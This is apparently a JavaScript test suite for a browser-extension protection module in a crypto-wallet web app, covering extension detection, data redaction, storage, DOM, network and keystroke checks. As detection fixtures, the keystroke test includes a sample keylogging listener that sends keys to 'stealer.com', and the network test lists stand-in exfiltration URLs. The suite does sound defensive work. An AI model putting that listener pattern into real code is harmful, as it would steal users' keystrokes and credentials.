/**
 * Browser Extension Protection Test Suite
 * 
 * Tests all protection mechanisms against malicious browser extension attacks
 */

import browserExtensionProtection from './browserExtensionProtection.js';

// Mock crypto API for testing
const mockCrypto = {
  subtle: {
    generateKey: jest.fn(),
    importKey: jest.fn(),
    deriveKey: jest.fn(),
    encrypt: jest.fn(),
    decrypt: jest.fn(),
    exportKey: jest.fn()
  },
  getRandomValues: jest.fn()
};

// Mock fetch for testing
const mockFetch = jest.fn();

// Setup mocks
beforeAll(() => {
  // Mock Web Crypto API
  Object.defineProperty(window, 'crypto', {
    value: mockCrypto,
    writable: true
  });

  // Mock fetch
  global.fetch = mockFetch;

  // Mock console methods
  global.console = {
    log: jest.fn(),
    warn: jest.fn(),
    error: jest.fn(),
    info: jest.fn()
  };
});

// Test data
const testData = {
  sensitiveData: {
    wallet: '11111111111111111111111111111112',
    privateKey: 'secret-private-key',
    seedPhrase: 'word1 word2 word3 word4 word5 word6 word7 word8 word9 word10 word11 word12',
    password: 'secret-password',
    adminToken: 'eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9...'
  },
  maliciousExtensions: [
    'chrome-extension://wallet-stealer',
    'chrome-extension://key-logger',
    'chrome-extension://password-grabber',
    'chrome-extension://crypto-hijacker'
  ],
  suspiciousSelectors: [
    'input[data-wallet]',
    'input[data-private-key]',
    'input[data-seed-phrase]',
    '[data-extension]',
    '[data-keylogger]'
  ]
};

/**
 * Test Browser Extension Protection Initialization
 */
async function testInitialization() {
  console.log('\n🧪 Testing Browser Extension Protection Initialization...');

  const result = await browserExtensionProtection.initialize();
  const status = browserExtensionProtection.getStatus();

  const initSuccess = result === true;
  const statusValid = status.isInitialized === true;
  const configValid = typeof status.config === 'object';

  console.log(`✅ Initialization: ${initSuccess ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Status valid: ${statusValid ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Config valid: ${configValid ? 'PASSED' : 'FAILED'}`);

  return initSuccess && statusValid && configValid;
}

/**
 * Test Extension Detection
 */
async function testExtensionDetection() {
  console.log('\n🧪 Testing Extension Detection...');

  // Test malicious extension detection
  const maliciousDetection = testData.maliciousExtensions.every(extension =>
    browserExtensionProtection.isSuspiciousExtension(extension)
  );

  // Test legitimate extension (should not be flagged)
  const legitimateExtension = 'https://Trustfun.xyz/script.js';
  const legitimateDetection = !browserExtensionProtection.isSuspiciousExtension(legitimateExtension);

  console.log(`✅ Malicious extension detection: ${maliciousDetection ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Legitimate extension detection: ${legitimateDetection ? 'PASSED' : 'FAILED'}`);

  return maliciousDetection && legitimateDetection;
}

/**
 * Test Sensitive Data Filtering
 */
async function testDataFiltering() {
  console.log('\n🧪 Testing Sensitive Data Filtering...');

  // Test string filtering
  const sensitiveString = 'My wallet address is 11111111111111111111111111111112';
  const filteredString = browserExtensionProtection.filterSensitiveString(sensitiveString);
  const stringFiltered = !filteredString.includes('11111111111111111111111111111112');

  // Test object filtering
  const sensitiveObject = { ...testData.sensitiveData };
  const filteredObject = browserExtensionProtection.filterSensitiveData(sensitiveObject);
  const objectFiltered = Object.values(filteredObject).every(value => value === '[REDACTED]');

  // Test array filtering
  const sensitiveArray = [testData.sensitiveData.wallet, 'normal-data'];
  const filteredArray = browserExtensionProtection.filterSensitiveData(sensitiveArray);
  const arrayFiltered = filteredArray[0] === '[REDACTED]' && filteredArray[1] === 'normal-data';

  console.log(`✅ String filtering: ${stringFiltered ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Object filtering: ${objectFiltered ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Array filtering: ${arrayFiltered ? 'PASSED' : 'FAILED'}`);

  return stringFiltered && objectFiltered && arrayFiltered;
}

/**
 * Test Storage Protection
 */
async function testStorageProtection() {
  console.log('\n🧪 Testing Storage Protection...');

  // Test sensitive key detection
  const sensitiveKeys = ['wallet', 'privateKey', 'seedPhrase', 'password'];
  const sensitiveKeyDetection = sensitiveKeys.every(key =>
    browserExtensionProtection.isSensitiveKey(key)
  );

  // Test non-sensitive key detection
  const nonSensitiveKeys = ['theme', 'language', 'displaySettings'];
  const nonSensitiveKeyDetection = nonSensitiveKeys.every(key =>
    !browserExtensionProtection.isSensitiveKey(key)
  );

  console.log(`✅ Sensitive key detection: ${sensitiveKeyDetection ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Non-sensitive key detection: ${nonSensitiveKeyDetection ? 'PASSED' : 'FAILED'}`);

  return sensitiveKeyDetection && nonSensitiveKeyDetection;
}

/**
 * Test DOM Protection
 */
async function testDOMProtection() {
  console.log('\n🧪 Testing DOM Protection...');

  // Test suspicious selector detection
  const suspiciousSelectorDetection = testData.suspiciousSelectors.every(selector =>
    browserExtensionProtection.isSuspiciousSelector(selector)
  );

  // Test legitimate selector detection
  const legitimateSelectors = ['.button', '#header', 'div.container'];
  const legitimateSelectorDetection = legitimateSelectors.every(selector =>
    !browserExtensionProtection.isSuspiciousSelector(selector)
  );

  console.log(`✅ Suspicious selector detection: ${suspiciousSelectorDetection ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Legitimate selector detection: ${legitimateSelectorDetection ? 'PASSED' : 'FAILED'}`);

  return suspiciousSelectorDetection && legitimateSelectorDetection;
}

/**
 * Test Network Protection
 */
async function testNetworkProtection() {
  console.log('\n🧪 Testing Network Protection...');

  // Test suspicious request detection
  const suspiciousRequests = [
    'https://wallet-stealer.com/api/steal',
    'https://key-logger.com/api/log',
    'https://password-grabber.com/api/grab'
  ];

  const suspiciousRequestDetection = suspiciousRequests.every(url =>
    browserExtensionProtection.isSuspiciousRequest(url, {})
  );

  // Test legitimate request detection
  const legitimateRequests = [
    'https://Trustfun.xyz/api/tokens',
    'https://api.coingecko.com/api/v3/simple/price'
  ];

  const legitimateRequestDetection = legitimateRequests.every(url =>
    !browserExtensionProtection.isSuspiciousRequest(url, {})
  );

  console.log(`✅ Suspicious request detection: ${suspiciousRequestDetection ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Legitimate request detection: ${legitimateRequestDetection ? 'PASSED' : 'FAILED'}`);

  return suspiciousRequestDetection && legitimateRequestDetection;
}

/**
 * Test Keystroke Protection
 */
async function testKeystrokeProtection() {
  console.log('\n🧪 Testing Keystroke Protection...');

  // Test suspicious keystroke listener detection
  const suspiciousListeners = [
    'function(e) { localStorage.setItem("key", e.key); }',
    'function(e) { fetch("https://stealer.com", {body: e.key}); }',
    'function(e) { XMLHttpRequest.send(e.key); }'
  ];

  const suspiciousListenerDetection = suspiciousListeners.every(listener =>
    browserExtensionProtection.isSuspiciousKeystrokeListener(listener)
  );

  // Test legitimate keystroke listener detection
  const legitimateListeners = [
    'function(e) { console.log("Key pressed"); }',
    'function(e) { if (e.key === "Enter") submitForm(); }'
  ];

  const legitimateListenerDetection = legitimateListeners.every(listener =>
    !browserExtensionProtection.isSuspiciousKeystrokeListener(listener)
  );

  console.log(`✅ Suspicious listener detection: ${suspiciousListenerDetection ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Legitimate listener detection: ${legitimateListenerDetection ? 'PASSED' : 'FAILED'}`);

  return suspiciousListenerDetection && legitimateListenerDetection;
}

/**
 * Test Suspicious Activity Recording
 */
async function testActivityRecording() {
  console.log('\n🧪 Testing Suspicious Activity Recording...');

  const initialActivityCount = browserExtensionProtection.suspiciousActivity.length;

  // Record some suspicious activity
  browserExtensionProtection.recordSuspiciousActivity('test_activity', {
    type: 'test',
    details: 'test details'
  });

  const finalActivityCount = browserExtensionProtection.suspiciousActivity.length;
  const activityRecorded = finalActivityCount > initialActivityCount;

  // Check if activity was recorded correctly
  const lastActivity = browserExtensionProtection.suspiciousActivity[browserExtensionProtection.suspiciousActivity.length - 1];
  const activityValid = lastActivity &&
    lastActivity.type === 'test_activity' &&
    lastActivity.details.type === 'test';

  console.log(`✅ Activity recording: ${activityRecorded ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Activity validation: ${activityValid ? 'PASSED' : 'FAILED'}`);

  return activityRecorded && activityValid;
}

/**
 * Test Auto-Lock Mechanism
 */
async function testAutoLock() {
  console.log('\n🧪 Testing Auto-Lock Mechanism...');

  // Temporarily lower threshold for testing
  const originalThreshold = browserExtensionProtection.config.autoLockThreshold;
  browserExtensionProtection.config.autoLockThreshold = 1;

  // Mock window.location
  const originalLocation = window.location;
  delete window.location;
  window.location = { href: '' };

  // Mock document.body.appendChild
  const originalAppendChild = document.body.appendChild;
  document.body.appendChild = jest.fn();

  // Trigger auto-lock
  browserExtensionProtection.triggerAutoLock();

  // Check if security alert was shown
  const alertShown = document.body.appendChild.mock.calls.length > 0;

  // Restore mocks
  window.location = originalLocation;
  document.body.appendChild = originalAppendChild;
  browserExtensionProtection.config.autoLockThreshold = originalThreshold;

  console.log(`✅ Auto-lock mechanism: ${alertShown ? 'PASSED' : 'FAILED'}`);

  return alertShown;
}

/**
 * Test Configuration Management
 */
async function testConfiguration() {
  console.log('\n🧪 Testing Configuration Management...');

  const originalConfig = { ...browserExtensionProtection.config };

  // Test config update
  const newConfig = { scanInterval: 10000 };
  browserExtensionProtection.updateConfig(newConfig);

  const configUpdated = browserExtensionProtection.config.scanInterval === 10000;

  // Test disable functionality
  browserExtensionProtection.disable();
  const disabled = !browserExtensionProtection.isInitialized;

  // Restore original config
  browserExtensionProtection.config = originalConfig;
  browserExtensionProtection.isInitialized = true;

  console.log(`✅ Config update: ${configUpdated ? 'PASSED' : 'FAILED'}`);
  console.log(`✅ Disable functionality: ${disabled ? 'PASSED' : 'FAILED'}`);

  return configUpdated && disabled;
}

/**
 * Test Security Scan
 */
async function testSecurityScan() {
  console.log('\n🧪 Testing Security Scan...');

  // Mock document.querySelectorAll
  const originalQuerySelectorAll = document.querySelectorAll;
  document.querySelectorAll = jest.fn().mockReturnValue([]);

  // Perform security scan
  browserExtensionProtection.performSecurityScan();

  // Check if scan was performed
  const scanPerformed = browserExtensionProtection.lastScan !== null;

  // Restore original method
  document.querySelectorAll = originalQuerySelectorAll;

  console.log(`✅ Security scan: ${scanPerformed ? 'PASSED' : 'FAILED'}`);

  return scanPerformed;
}

/**
 * Test Status Reporting
 */
async function testStatusReporting() {
  console.log('\n🧪 Testing Status Reporting...');

  const status = browserExtensionProtection.getStatus();

  const statusValid = status &&
    typeof status.isInitialized === 'boolean' &&
    typeof status.protectionLevel === 'string' &&
    Array.isArray(status.detectedExtensions) &&
    typeof status.suspiciousActivity === 'number' &&
    typeof status.blockedAttempts === 'number' &&
    typeof status.config === 'object';

  console.log(`✅ Status reporting: ${statusValid ? 'PASSED' : 'FAILED'}`);

  return statusValid;
}

/**
 * Run all tests
 */
async function runAllTests() {
  console.log('🛡️ Browser Extension Protection Test Suite');
  console.log('==========================================');

  const tests = [
    testInitialization,
    testExtensionDetection,
    testDataFiltering,
    testStorageProtection,
    testDOMProtection,
    testNetworkProtection,
    testKeystrokeProtection,
    testActivityRecording,
    testAutoLock,
    testConfiguration,
    testSecurityScan,
    testStatusReporting
  ];

  const results = [];

  for (const test of tests) {
    try {
      const result = await test();
      results.push(result);
    } catch (error) {
      console.error(`❌ Test failed: ${test.name}`, error);
      results.push(false);
    }
  }

  const passedTests = results.filter(result => result === true).length;
  const totalTests = results.length;
  const successRate = (passedTests / totalTests) * 100;

  console.log('\n📊 Test Results Summary');
  console.log('======================');
  console.log(`Total Tests: ${totalTests}`);
  console.log(`Passed: ${passedTests}`);
  console.log(`Failed: ${totalTests - passedTests}`);
  console.log(`Success Rate: ${successRate.toFixed(1)}%`);

  if (successRate >= 90) {
    console.log('🎉 Browser Extension Protection: EXCELLENT');
  } else if (successRate >= 80) {
    console.log('✅ Browser Extension Protection: GOOD');
  } else if (successRate >= 70) {
    console.log('⚠️ Browser Extension Protection: NEEDS IMPROVEMENT');
  } else {
    console.log('❌ Browser Extension Protection: FAILED');
  }

  return {
    totalTests,
    passedTests,
    failedTests: totalTests - passedTests,
    successRate,
    results
  };
}

// Export for use
export {
  runAllTests,
  testInitialization,
  testExtensionDetection,
  testDataFiltering,
  testStorageProtection,
  testDOMProtection,
  testNetworkProtection,
  testKeystrokeProtection,
  testActivityRecording,
  testAutoLock,
  testConfiguration,
  testSecurityScan,
  testStatusReporting
};

// Run tests if called directly
if (typeof window !== 'undefined' && window.location.href.includes('test')) {
  runAllTests().catch(console.error);
} 